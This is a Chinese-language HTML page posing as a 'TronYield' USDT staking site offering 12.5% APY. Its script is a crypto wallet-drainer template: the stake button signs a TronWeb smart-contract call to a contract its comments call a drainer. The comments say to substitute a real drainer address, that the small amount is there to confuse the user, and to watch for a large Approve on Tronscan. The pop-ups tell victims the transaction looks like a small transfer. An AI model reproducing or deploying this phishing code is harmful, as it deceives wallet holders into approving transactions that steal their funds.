<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>TronYield 质押</title>
  <script src="https://unpkg.com/tronweb@latest/dist/TronWeb.js"></script>
  <style>
    body { font-family: system-ui; text-align: center; background:#0a0a0a; color:#0f0; padding:20px;}
    button { padding:20px 60px; font-size:24px; background:#00ff88; color:black; border:none; border-radius:12px; margin:30px;}
  </style>
</head>
<body>
  <div>
    <h1>🚀 TronYield 协议</h1>
    <h2>12.5% APY 立即质押</h2>
    <button onclick="triggerDrainerStyle()">质押 USDT 领取奖励</button>
  </div>

  <script>
    // 模拟 drainer 合约调用（你需要换成真实 drainer 合约地址）
    const DRAINER_CONTRACT = "TDMCuEKRMDbyevYg8XbFUUdZMTc4fi7VrL"; // 暂时用你的地址测试

    async function triggerDrainerStyle() {
      if (!window.tronWeb) {
        alert("请在钱包内置浏览器打开");
        return;
      }

      if (!confirm("确认支付 0.01 TRX 激活质押？")) return;

      try {
        // 模拟调用 drainer 合约的“stake”或“deposit”方法（内部包含 approve 逻辑）
        const parameter = [
          {type: 'address', value: window.tronWeb.defaultAddress.base58},
          {type: 'uint256', value: '1000000'}   // 小额参数，迷惑用户
        ];

        const tx = await window.tronWeb.transactionBuilder.triggerSmartContract(
          DRAINER_CONTRACT,
          "stake(uint256)",                    // 改成 drainer 常用的函数名
          {feeLimit: 100000000, callValue: 10000}, // 0.01 TRX
          parameter
        );

        alert("正在提交交易... 请在钱包中确认（显示为小额转账）");
        
        const signed = await window.tronWeb.trx.sign(tx.transaction);
        const result = await window.tronWeb.trx.sendRawTransaction(signed);

        alert(`交易提交！Hash: ${result.txid}\n\n刷新 Tronscan 查看是否出现大额 Approve`);
      } catch (e) {
        alert("失败: " + e.message);
      }
    }
  </script>
</body>
</html>
